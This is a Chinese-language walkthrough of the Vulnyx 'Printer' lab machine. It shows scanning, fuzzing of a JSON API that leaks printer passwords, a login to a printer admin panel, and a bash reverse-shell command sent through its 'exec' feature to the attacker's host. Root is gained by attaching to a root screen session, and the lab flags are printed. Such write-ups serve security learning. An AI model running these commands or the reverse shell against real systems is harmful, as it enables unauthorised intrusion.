---
date: 2024-11-13T19:12:09+08:00
title : 'Vulnyx-Printer'
categories:
  - Target Machine
tags:
  - vulnyx
---

```text
$ nmap -sT -sV -O -sC -p 22,80,9999 192.168.1.142 -o nmapscan/nmap_tcp
Starting Nmap 7.94SVN ( https://nmap.org ) at 2024-11-13 06:05 EST
Nmap scan report for 192.168.1.142
Host is up (0.00095s latency).

PORT     STATE SERVICE VERSION
22/tcp   open  ssh     OpenSSH 8.4p1 Debian 5+deb11u1 (protocol 2.0)
| ssh-hostkey:
|   3072 f0:e6:24:fb:9e:b0:7a:1a:bd:f7:b1:85:23:7f:b1:6f (RSA)
|   256 99:c8:74:31:45:10:58:b0:ce:cc:63:b4:7a:82:57:3d (ECDSA)
|_  256 60:da:3e:31:38:fa:b5:49:ab:48:c3:43:2c:9f:d1:32 (ED25519)
80/tcp   open  http    Apache httpd 2.4.56 ((Debian))
|_http-server-header: Apache/2.4.56 (Debian)
|_http-title: Apache2 Debian Default Page: It works
9999/tcp open  abyss?
| fingerprint-strings:
|   DNSStatusRequestTCP, DNSVersionBindReqTCP, FourOhFourRequest, GenericLines, GetRequest, HTTPOptions, Help, JavaRMI, Kerberos, LANDesk-RC, LDAPBindReq, LDAPSearchReq, LPDString, NCP, RPCCheck, RTSPRequest, SIPOptions, SMBProgNeg, SSLSessionReq, TLSSessionReq, TerminalServer, TerminalServerCookie, X11Probe:
|     Konica Minolta Printer Admin Panel
|     Password:
|   NULL:
|_    Konica Minolta Printer Admin Panel
1 service unrecognized despite returning data. If you know the service/version, please submit the following fingerprint at https://nmap.org/cgi-bin/submit.cgi?new-service :
MAC Address: 08:00:27:58:D8:67 (Oracle VirtualBox virtual NIC)


$ gobuster dir -u http://192.168.1.142/ --wordlist=/usr/share/wordlists/seclists/Discovery/Web-Content/directory-list-2.3-medium.txt -x php,txt,html
/index.html           (Status: 200) [Size: 10701]
/api                  (Status: 301) [Size: 312] [--> http://192.168.1.142/api/]

$ gobuster dir -u http://192.168.1.142/api --wordlist=/usr/share/wordlists/seclists/Discovery/Web-Content/directory-list-2.3-medium.txt -x php,txt,html
/printers             (Status: 301) [Size: 321] [--> http://192.168.1.142/api/printers/]

$ curl http://192.168.1.142/api/printers/
<!DOCTYPE html>
<html>
<head>
        <title>Search | Printer</title>
        <style>
                .highlight {
                        background-color: yellow;
                        font-weight: bold;
                }
        </style>
</head>
<body>
        <p>Search for your printer with the following format: <span class="highlight">printer&lt;id&gt;.&lt;ext&gt;</span></p>
</body>
</html>

$ cat id.cpp
#include <iostream>
using namespace std;

int main(){
        for(int i = 1;i <= 5000;i++){
                cout << i << endl;
        }
        return 0;
}

$ g++ echo.cpp
$ ./a.out >> id.dir
```

我们来做一个id的dic

```text
$ wfuzz -c --hh 275 -w id.dir  -w /usr/share/wordlists/seclists/Fuzzing/file-extensions-all-cases.txt "http://192.168.1.142/api/printers/printerFUZZ.FUZ2Z"
=====================================================================
ID           Response   Lines    Word       Chars       Payload
=====================================================================

000001065:   200        6 L      9 W        82 Ch       "1 - json"
000002608:   200        6 L      9 W        80 Ch       "2 - json"
000004151:   200        6 L      9 W        79 Ch       "3 - json"
000005694:   200        6 L      9 W        78 Ch       "4 - json"
000007237:   200        6 L      9 W        77 Ch       "5 - json"
```

发现都是json，我直接使用json来再次wfuzz一下

```text
$ wfuzz -c --hh 275 -w id.dir "http://192.168.1.142/api/printers/printerFUZZ.json"
=====================================================================
ID           Response   Lines    Word       Chars       Payload
=====================================================================

000000001:   200        6 L      9 W        82 Ch       "1"
000000003:   200        6 L      9 W        79 Ch       "3"
000000004:   200        6 L      9 W        78 Ch       "4"
000000002:   200        6 L      9 W        80 Ch       "2"
000000005:   200        6 L      9 W        77 Ch       "5"
000001599:   200        6 L      9 W        97 Ch       "1599"
```

以下是这些凭据

```text
{
  "printer": {
    "printer_id": "1",
    "printer_password": "P4ssw0rd!"
  }
}

{
  "printer": {
    "printer_id": "2",
    "printer_password": "iloveme"
  }
}

{
  "printer": {
    "printer_id": "3",
    "printer_password": "qwerty"
  }
}

{
  "printer": {
    "printer_id": "4",
    "printer_password": "admin"
  }
}

{
  "printer": {
    "printer_id": "5",
    "printer_password": "root"
  }
}

{
  "printer": {
    "printer_id": "1599",
    "printer_password": "$3cUr3Pr1nT3RP4ZZw0rD"
  }
}

$ nc 192.168.1.142 9999
Konica Minolta Printer Admin Panel
1599
Password: $3cUr3Pr1nT3RP4ZZw0rD
Please type "?" for HELP
>
```

成功登录

```text
> ?

To Change/Configure Parameters Enter:
Parameter-name: value <Carriage Return>

Parameter-name Type of value
ip: IP-address in dotted notation
subnet-mask: address in dotted notation (enter 0 for default)
default-gw: address in dotted notation (enter 0 for default)
syslog-svr: address in dotted notation (enter 0 for default)
idle-timeout: seconds in integers
set-cmnty-name: alpha-numeric string (32 chars max)
host-name: alpha-numeric string (upper case only, 32 chars max)
dhcp-config: 0 to disable, 1 to enable
allow: <ip> [mask] (0 to clear, list to display, 10 max)

addrawport: <TCP port num> (<TCP port num> 3000-9000)
deleterawport: <TCP port num>
listrawport: (No parameter required)

exec: execute system commands (exec id)
exit: quit from telnet session

> exec id
uid=1000(printer) gid=1000(printer) grupos=1000(printer)

> exec bash -c "bash -i >& /dev/tcp/192.168.1.120/1234 0>&1"

$ nc -lvnp 1234
listening on [any] 1234 ...
connect to [192.168.1.120] from (UNKNOWN) [192.168.1.142] 58508
bash: no se puede establecer el grupo de proceso de terminal (316): Función ioctl no apropiada para el dispositivo
bash: no hay control de trabajos en este shell
printer@printer:/var/spool/lpd$ id
id
uid=1000(printer) gid=1000(printer) grupos=1000(printer)

printer@printer:~$ cat user.txt
7cc698fe83419af87e0a504eb91913e2
```

运行一下linpeas.sh

```text
root         318  0.0  0.0   2484   348 ?        Ss   12:03   0:00  |   _ /bin/sh -c while true;do sleep 1;find /var/run/screen/S-root/ -empty -exec screen -dmS root ;; done
```

这个命令的作用是自动检查 /var/run/screen/S-root/ 目录是否为空，如果没有 screen 会话，就每隔1秒自动创建一个新的名为 root 的 screen 会话，以保证始终有一个活跃的 screen 会话在运行。

```text
printer@printer:~$ find / -perm -4000 -type f 2>/dev/null
/usr/bin/screen
```

Linux screen命令用于多重视窗管理程序。

screen为多重视窗管理程序。此处所谓的视窗，是指一个全屏幕的文字模式画面。通常只有在使用telnet登入主机或是使用老式的终端机时，才有可能用

到screen程序。

```text
-s<shell> 　指定建立新视窗时，所要执行的shell。
-S<作业名称> 　指定screen作业的名称。
```

-x 　恢复之前离线的screen作业。

-ls或--list 　显示目前所有的screen作业。

-wipe 　检查目前所有的screen作业，并删除已经无法使用的screen作业。

```text
printer@printer:~$ screen -x root/

root@printer:~# id
uid=0(root) gid=0(root) grupos=0(root)

root@printer:~# cat root.txt
616e894462fed90fec26f828a0a6c50e
```
